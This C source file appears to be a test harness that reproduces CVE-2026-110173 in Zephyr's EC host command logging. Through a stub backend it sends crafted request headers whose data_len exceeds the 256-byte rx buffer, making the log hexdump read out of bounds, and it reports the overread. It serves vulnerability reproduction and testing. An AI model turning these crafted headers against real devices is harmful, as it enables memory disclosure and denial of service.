/*
 * R27, class A. CVE-2026-110173: a host command request is given to ec_host_cmd_rx_notify() of the port, unmodified,
 * through a backend defined here. The handler thread of the port calls ec_host_cmd_log_request(), which hexdumps
 * header.data_len bytes from rx buffer + 8 (also for a request that verify_rx() has rejected). In deferred logging the
 * copy is memcpy() in z_log_msg_finalize(), in the handler thread, of (data_len & 0xFFF) bytes.
 * main.c only writes the request inside the 256-byte rx buffer. One crafted case per boot (CRAFT = 1, 2, 3), because
 * an exception aborts the handler thread of the port.
 */
#include "harness.h"
#include <zephyr/mgmt/ec_host_cmd/ec_host_cmd.h>
#include <zephyr/mgmt/ec_host_cmd/backend.h>

#ifndef CRAFT
#define CRAFT 1
#endif
#define HDR sizeof(struct ec_host_cmd_request_header)

static struct ec_host_cmd_rx_ctx *rxc;
static struct ec_host_cmd_tx_buf *txc;
static volatile int sends;
static volatile long last_result = -1;

static int be_init(const struct ec_host_cmd_backend *backend, struct ec_host_cmd_rx_ctx *rx_ctx,
		   struct ec_host_cmd_tx_buf *tx)
{
	ARG_UNUSED(backend);
	rxc = rx_ctx;
	txc = tx;
	return 0;
}
static int be_send(const struct ec_host_cmd_backend *backend)
{
	const struct ec_host_cmd_response_header *h = txc->buf;

	ARG_UNUSED(backend);
	last_result = h->result;
	sends++;
	return 0;
}
static const struct ec_host_cmd_backend_api be_api = { .init = be_init, .send = be_send };
static struct ec_host_cmd_backend be = { .api = &be_api };

struct tc { uint16_t data_len; uint16_t rx_len; };
static const struct tc benign[] = { { 8, 16 }, { 248, 256 } };
static const struct tc crafted[] = { { 249, 8 }, { 512, 8 }, { 0xFFF8, 8 } };
static struct tc cur;

static void t_req(void)
{
	struct ec_host_cmd_request_header *h = (void *)rxc->buf;
	uint8_t sum = 0;
	int before = sends;

	memset(rxc->buf, 0, 256);
	memset(rxc->buf + HDR, 0xA5, 256 - HDR);
	h->prtcl_ver = 3;
	h->cmd_id = 0x1234; /* no handler registered: an accepted request is answered "invalid command" */
	h->data_len = cur.data_len;
	/* checksum over the bytes that are really in the request */
	for (int i = 0; i < cur.rx_len; i++) {
		sum += rxc->buf[i];
	}
	h->checksum = (uint8_t)(-sum);
	rxc->len = cur.rx_len;
	ec_host_cmd_rx_notify();
	k_sleep(K_SECONDS(2)); /* the handler thread runs the request, then the log thread prints it */
	res = (sends != before) ? last_result : -1; /* EC result code of the response, -1 if none was sent */
}

static void one(struct tc c)
{
	const unsigned int copied = c.data_len & 0xFFF;
	const unsigned int end = HDR + copied; /* one past the last byte read */
	const char *o;
	char what[200];

	cur = c;
	o = run(t_req, 0);
	if (end > 256) {
		snprintk(what, sizeof(what), "hc_rx_buffer[256]; data_len=%u rx_len=%u; hexdump copies %u bytes from offset 8; first byte past at offset 256; %u bytes past",
			 c.data_len, c.rx_len, copied, end - 256);
	} else {
		snprintk(what, sizeof(what), "hc_rx_buffer[256]; data_len=%u rx_len=%u; hexdump copies %u bytes from offset 8; inside",
			 c.data_len, c.rx_len, copied);
	}
	printk("\n");
	ROW("CVE-2026-110173", "ec_host_cmd_log_request", what, o);
}

int main(void)
{
	int ret = ec_host_cmd_init(&be);

	k_sleep(K_MSEC(200));
	printk("OBJ|hc_rx_buffer|init=%d|len_max=%u|cap_length=%lu|craft=%d\n", ret,
	       rxc != NULL ? (unsigned int)rxc->len_max : 0U, rxc != NULL ? LEN(rxc->buf) : 0UL, CRAFT);
	if (ret != 0 || rxc == NULL) {
		return 0;
	}
	for (size_t i = 0; i < ARRAY_SIZE(benign); i++) {
		one(benign[i]);
	}
	one(crafted[CRAFT - 1]);
	printk("DONE|adv_orig_echc_R27\n");
	return 0;
}
